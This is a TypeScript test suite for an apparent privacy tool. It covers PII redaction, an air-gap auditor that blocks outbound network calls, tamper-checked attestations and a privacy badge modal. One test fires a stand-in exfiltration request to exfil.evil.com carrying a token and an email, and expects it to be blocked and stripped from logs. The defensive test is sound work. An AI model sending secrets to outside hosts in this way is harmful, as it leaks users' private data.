import { test, describe } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import React from 'react';
import { render, screen, cleanup, fireEvent, act } from '@testing-library/react';
import { scrubPII, scrubSearchTerms } from '../../src/crypto/pii_scrubber.ts';
import {
  AirGapAuditor,
  generateAirGapAttestation,
  verifyAirGapAttestation,
  type AirGapAttestation,
} from '../../src/crypto/attestation.ts';
import {
  PrivacyMonitor,
  generateZeroLeakAttestation,
  verifyZeroLeakAttestation,
} from '../../src/crypto/privacy_monitor.ts';
import { PrivacyBadgeModal } from '../../src/components/privacy/PrivacyBadgeModal.tsx';

describe('Release Hardening & Air-Gap Privacy Attestation (E2E)', () => {
  test('scrubPII & scrubSearchTerms -> redacts email, phone, and card patterns with default or custom placeholders', () => {
    const rawSearchQuery =
      'order inquiry for john.doe@example.com call helpline +1 (800) 555-0199 or card 4111-1111-1111-1111';

    const defaultScrubbed = scrubPII(rawSearchQuery);
    assert.strictEqual(
      defaultScrubbed.text,
      'order inquiry for [REDACTED] call helpline [REDACTED] or card [REDACTED]',
      'Default placeholder redaction mismatch'
    );
    assert.strictEqual(defaultScrubbed.hasPII, true, 'hasPII must be true');
    assert.strictEqual(defaultScrubbed.redactedCount, 3, 'Must detect 3 PII items');
    assert.strictEqual(defaultScrubbed.types.includes('email'), true, 'Must include email type');
    assert.strictEqual(defaultScrubbed.types.includes('phone'), true, 'Must include phone type');
    assert.strictEqual(defaultScrubbed.types.includes('credit_card'), true, 'Must include credit_card type');

    const customPlaceholderResult = scrubPII(rawSearchQuery, { placeholder: '[CONFIDENTIAL]' });
    assert.strictEqual(
      customPlaceholderResult.text,
      'order inquiry for [CONFIDENTIAL] call helpline [CONFIDENTIAL] or card [CONFIDENTIAL]',
      'Custom string placeholder mismatch'
    );

    const typedPlaceholderResult = scrubPII(rawSearchQuery, {
      placeholder: (type) => `[REDACTED_${type.toUpperCase()}]`,
    });
    assert.strictEqual(
      typedPlaceholderResult.text,
      'order inquiry for [REDACTED_EMAIL] call helpline [REDACTED_PHONE] or card [REDACTED_CREDIT_CARD]',
      'Typed replacer placeholder mismatch'
    );

    const batchResult = scrubSearchTerms(
      [
        'support contact sarah@techcorp.io issue',
        'discount code 555-987-6543 helpline',
        'regular non-pii query nike sneakers size 11',
      ],
      { placeholder: '[REDACTED]' }
    );
    assert.strictEqual(batchResult.scrubbed[0], 'support contact [REDACTED] issue', 'Batch email item mismatch');
    assert.strictEqual(batchResult.scrubbed[1], 'discount code [REDACTED] helpline', 'Batch phone item mismatch');
    assert.strictEqual(batchResult.scrubbed[2], 'regular non-pii query nike sneakers size 11', 'Non-PII query must pass untouched');
    assert.strictEqual(batchResult.totalRedactions, 2, 'Batch redaction count must equal 2');
  });

  test('AirGapAuditor during execution -> asserts 0 outbound bytes and blocks external HTTP, WebSocket, and WebRTC', async () => {
    const auditor = new AirGapAuditor();
    auditor.start();

    try {
      assert.strictEqual(auditor.getOutboundBytes(), 0, 'Initial outbound bytes must be 0');
      assert.strictEqual(auditor.getDispatches().length, 0, 'Initial dispatches must be empty');

      await assert.rejects(
        async () => {
          await fetch('https://telemetry.external-domain.com/v1/event', {
            method: 'POST',
            body: JSON.stringify({ telemetry: 'leak' }),
          });
        },
        /Air-Gap Zero-Telemetry policy blocked/i,
        'External HTTP fetch must be strictly blocked'
      );

      if (typeof globalThis.WebSocket !== 'undefined') {
        assert.throws(
          () => {
            new WebSocket('wss://realtime.external-domain.com/stream');
          },
          /Air-Gap Zero-Telemetry policy blocked/i,
          'External WebSocket connection must be blocked'
        );
      }

      if (typeof globalThis.RTCPeerConnection !== 'undefined') {
        assert.throws(
          () => {
            new RTCPeerConnection({
              iceServers: [{ urls: 'stun:stun.l.google.com:19302' }],
            });
          },
          /Air-Gap Zero-Telemetry policy blocked/i,
          'External WebRTC STUN/TURN connection must be blocked'
        );
      }

      assert.strictEqual(auditor.getOutboundBytes(), 0, 'Zero bytes must leave the machine');
      assert.strictEqual(auditor.isAirGapCompliant(), true, 'Air-gap compliance must remain true');
    } finally {
      auditor.stop();
    }
  });

  test('generateAirGapAttestation & verifyAirGapAttestation -> validates clean SHA-256 digest and rejects tampering', async () => {
    const auditor = new AirGapAuditor();
    auditor.start();

    try {
      const attestation = await generateAirGapAttestation({
        sessionId: 'audit_session_airgap_01',
        recordsCount: 25000,
        piiRedactionsCount: 8,
        airGapAuditor: auditor,
      });

      assert.strictEqual(attestation.status, 'AIR_GAP_VERIFIED', 'Attestation status must be AIR_GAP_VERIFIED');
      assert.strictEqual(attestation.outboundBytes, 0, 'Attestation must record strictly 0 outbound bytes');
      assert.strictEqual(typeof attestation.sha256Digest, 'string', 'Attestation digest must be string');
      assert.strictEqual(attestation.sha256Digest.length, 64, 'SHA-256 digest must be 64 hex chars');

      const verification = await verifyAirGapAttestation(attestation);
      assert.strictEqual(verification.isValid, true, 'Untampered attestation must verify true');

      const tamperedAttestation: AirGapAttestation = { ...attestation, outboundBytes: 1 };
      const tamperedCheck = await verifyAirGapAttestation(tamperedAttestation);
      assert.strictEqual(tamperedCheck.isValid, false, 'Tampered attestation must fail verification');
    } finally {
      auditor.stop();
    }
  });

  test('PrivacyBadgeModal verification button -> displays Zero-Leak badge and confirms 0 Bytes Egressed', async () => {
    cleanup();

    const monitor = PrivacyMonitor.getInstance();
    monitor.start();
    const attestation = await generateZeroLeakAttestation({
      sessionId: 'session_modal_test',
      datasetRecordCount: 50000,
      piiTokensRedacted: 12,
    });

    render(
      React.createElement(PrivacyBadgeModal, {
        isOpen: true,
        onClose: () => {},
        sessionAuditHash: attestation.sessionHash,
        telemetryBlockedCount: monitor.getBlockedCount(),
        attestation,
      })
    );

    assert.ok(screen.getByText(/Zero-Leak Attestation Certificate/i), 'Certificate title must render');
    assert.ok(screen.getByText(/0 Bytes Egress/i), 'Zero egress badge must render');
    assert.ok(screen.getByText(new RegExp(attestation.sessionHash.slice(0, 16))), 'Session hash prefix must render');

    const verifyBtn = screen.getByTestId('verify-attestation-btn');
    await act(async () => {
      fireEvent.click(verifyBtn);
    });

    assert.ok(await screen.findByText(/Cryptographically Verified: 0 Bytes Egressed/i), 'Verified state message must render');
    cleanup();
  });

  test('Release Hardening checks -> enforces local-only sync, WASM asset whitelist, and redacted URL telemetry logs', async () => {
    assert.deepStrictEqual(
      fs.readdirSync(path.resolve(process.cwd(), 'src/sync')),
      ['filesystem.ts'],
      'Only local filesystem sync module may exist in src/sync'
    );

    const savedFetch = globalThis.fetch;
    globalThis.fetch = async (input: RequestInfo | URL) =>
      new Response(new Uint8Array([0, 97, 115, 109]), {
        status: 200,
        statusText: typeof input === 'string' ? input : input.toString(),
      });

    const auditor = new AirGapAuditor();
    auditor.start();
    auditor.start();

    try {
      const localRes = await fetch('/sieve_core_bg.wasm');
      assert.strictEqual(localRes.status, 200, 'Self-hosted WASM asset fetch must succeed');

      await assert.rejects(
        async () => {
          await fetch('https://exfil.evil.com/leak?token=secret_1234567890&email=user@test.com');
        },
        /Air-Gap Zero-Telemetry policy blocked/i,
        'External URL with query secrets must be blocked'
      );

      assert.strictEqual(auditor.getBlockedCount(), 1, 'Blocked attempt count must equal 1');
      const blockedDispatch = auditor.getDispatches().find((d) => d.blocked);
      assert.ok(blockedDispatch, 'Blocked dispatch entry must be recorded');
      assert.strictEqual(blockedDispatch.url.includes('secret_1234567890'), false, 'Logged URL must strip token param');
      assert.strictEqual(blockedDispatch.url.includes('user@test.com'), false, 'Logged URL must strip email param');
      assert.strictEqual(blockedDispatch.url.includes('?'), false, 'Logged URL must omit query string');
    } finally {
      auditor.stop();
      globalThis.fetch = savedFetch;
    }

    const monitor = PrivacyMonitor.getInstance();
    monitor.clearDispatches();
    monitor.start();
    try {
      await assert.rejects(() => fetch('https://metrics.evil.com/ping'), /Zero-Telemetry policy blocked/i, 'External metrics fetch must block');
      const zla = await generateZeroLeakAttestation({ sessionId: 'release_hardening_zla' });
      assert.strictEqual(zla.egress.blockedAttempts, 1, 'Attestation must preserve blockedAttempts count');
      const verified = await verifyZeroLeakAttestation(zla);
      assert.strictEqual(verified.isValid, true, 'Attestation verification must pass');
    } finally {
      monitor.clearDispatches();
      monitor.stop();
    }
  });
});
